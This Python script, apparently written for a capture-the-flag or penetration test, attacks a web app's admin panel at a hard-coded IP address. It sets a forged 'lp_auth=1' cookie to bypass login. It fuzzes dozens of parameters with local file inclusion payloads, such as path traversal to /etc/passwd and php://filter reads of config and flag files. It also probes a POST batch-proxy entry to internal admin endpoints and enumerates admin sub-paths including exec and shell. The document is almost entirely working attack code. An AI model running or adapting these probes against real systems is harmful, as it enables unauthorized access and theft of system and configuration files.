# -*- coding: utf-8 -*-
"""t90: 后台 HTML 的三个未测假设
(A) /admin 参数 LFI（lp_auth=1 下）
(B) POST /admin 是否有「批量代理」入口（仪表盘文案：后台批量操作是 REST 聚合端点的封装）
(C) /admin/<sub> 带 lp_auth=1
"""
import hashlib, json, time, itertools
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests

BASE = "http://110.42.47.164:32092"
CK = {"Cookie": "lp_auth=1", "User-Agent": "Mozilla/5.0", "Connection": "close"}
S = requests.Session()

def get(path, params=None, headers=None, timeout=15):
    for i in range(3):
        try:
            h = dict(CK)
            if headers: h.update(headers)
            return S.get(BASE + path, params=params, headers=h, timeout=timeout, allow_redirects=False)
        except Exception:
            if i == 2: return None
            time.sleep(0.4)

def post(path, data=None, jsonb=None, headers=None, timeout=15):
    for i in range(3):
        try:
            h = dict(CK)
            if headers: h.update(headers)
            return S.post(BASE + path, data=data, json=jsonb, headers=h, timeout=timeout, allow_redirects=False)
        except Exception:
            if i == 2: return None
            time.sleep(0.4)

base = get("/admin")
BL, BM = len(base.content), hashlib.md5(base.content).hexdigest()
print("baseline /admin+lp_auth -> %d %s" % (BL, BM[:8]))

# 参照：无 cookie 的 /admin 和 一个 404
nb = S.get(BASE + "/admin", headers={"User-Agent": "Mozilla/5.0"}, timeout=15)
print("no-cookie /admin -> %d %s" % (len(nb.content), hashlib.md5(nb.content).hexdigest()[:8]))
nf = get("/admin/zzz_nope")
print("/admin/zzz_nope -> %d %s" % (nf.status_code, len(nf.content)))

# ---------- A. LFI 参数 ----------
print("\n=== A. /admin 参数 LFI ===")
pnames = ["view", "page", "tpl", "template", "file", "include", "inc", "load", "path",
          "section", "panel", "module", "tab", "dir", "doc", "part", "content", "page_name",
          "theme", "layout", "render", "partial", "block", "component", "widget", "area",
          "mode", "type", "name", "p", "s", "f", "v", "x"]
ploads = ["../../../../etc/passwd", "../../../etc/passwd", "../../etc/passwd",
          "/etc/passwd", "....//....//etc/passwd", "..%2F..%2Fetc%2Fpasswd",
          "php://filter/convert.base64-encode/resource=../../config",
          "php://filter/convert.base64-encode/resource=../config",
          "php://filter/resource=/etc/passwd",
          "../../app/config", "../../app/config.php", "../config", "config", "options",
          "flag", "flag.php", "settings", "dashboard", "options.php", "nope_zzz_404"]
hits = []
for pn, pl in itertools.product(pnames, ploads):
    r = get("/admin", params={pn: pl})
    if r is None: continue
    lm = hashlib.md5(r.content).hexdigest()
    txt = r.text
    if (len(r.content) != BL or lm != BM):
        sig = []
        if "root:x:" in txt: sig.append("PASSWD!")
        if "Fatal error" in txt or "Warning" in txt: sig.append("PHPERR")
        if "仪表盘" not in txt: sig.append("no-dashboard")
        print("  *** %-12s=%-45s st=%d len=%d %s %s"
              % (pn, pl[:45], r.status_code, len(r.content), lm[:8], ",".join(sig)))
        hits.append((pn, pl))
print("  A 命中 %d / %d" % (len(hits), len(pnames)*len(ploads)))

# ---------- B. POST /admin 批量代理 ----------
print("\n=== B. POST /admin 批量代理入口 ===")
INNER = json.dumps({"requests": [
    {"path": "/lp-json/lp/v2/ping?echo=PROXY_MARK"},
    {"path": "/lp-json/lp/v2/admin/options"},
]})
INNER_ARR = json.dumps([{"path": "/lp-json/lp/v2/ping?echo=PROXY_MARK"}])
fieldnames = ["requests", "batch", "payload", "data", "json", "body", "sub", "req", "request",
              "subrequests", "items", "calls", "ops", "operations", "aggregate", "aggregation",
              "batch_requests", "sub_requests", "list", "queue", "tasks", "struct", "args",
              "params", "input", "content", "raw", "text", "value", "lp_requests", "r",
              "queries", "calls_json", "batchdata", "batch_data", "request_body"]
found = []
for fn in fieldnames:
    for val in (INNER, INNER_ARR):
        for as_json in (False, True):
            if as_json:
                r = post("/admin", jsonb={fn: json.loads(val)})
            else:
                r = post("/admin", data={fn: val})
            if r is None: continue
            lm = hashlib.md5(r.content).hexdigest()
            txt = r.text
            if lm != BM or "PROXY_MARK" in txt or '"responses"' in txt or r.status_code != 200:
                print("  *** field=%-16s json=%-5s st=%d len=%d %s mark=%s resp=%s"
                      % (fn, as_json, r.status_code, len(r.content), lm[:8],
                         "PROXY_MARK" in txt, '"responses"' in txt))
                print("      body:", txt[:300].replace("\n", " "))
                found.append((fn, as_json, r.status_code))
print("  B 命中 %d" % len(found))

# ---------- C. /admin/<sub> 带 lp_auth ----------
print("\n=== C. /admin/<sub> 带 lp_auth ===")
subs = ["options", "settings", "config", "flag", "dashboard", "system", "site", "users",
        "user", "profile", "account", "backup", "debug", "stats", "tools", "logs", "log",
        "batch", "import", "export", "posts", "post", "comments", "comment", "tags", "tag",
        "media", "upload", "files", "file", "read", "view", "run", "exec", "cmd", "shell",
        "phpinfo", "info", "status", "health", "api", "rest", "json", "data", "db", "sql",
        "theme", "themes", "plugin", "plugins", "cache", "index", "home", "main", "admin"]
found2 = []
for s in subs:
    r = get("/admin/" + s)
    if r is None: continue
    if r.status_code != 404 or len(r.content) != len(nf.content):
        print("  *** /admin/%-12s st=%d len=%d %s" % (s, r.status_code, len(r.content),
                                                      hashlib.md5(r.content).hexdigest()[:8]))
        found2.append(s)
    # 带 query 的变体
    r2 = get("/admin/" + s, params={"lp_auth": "1"})
print("  C 命中 %d / %d" % (len(found2), len(subs)))
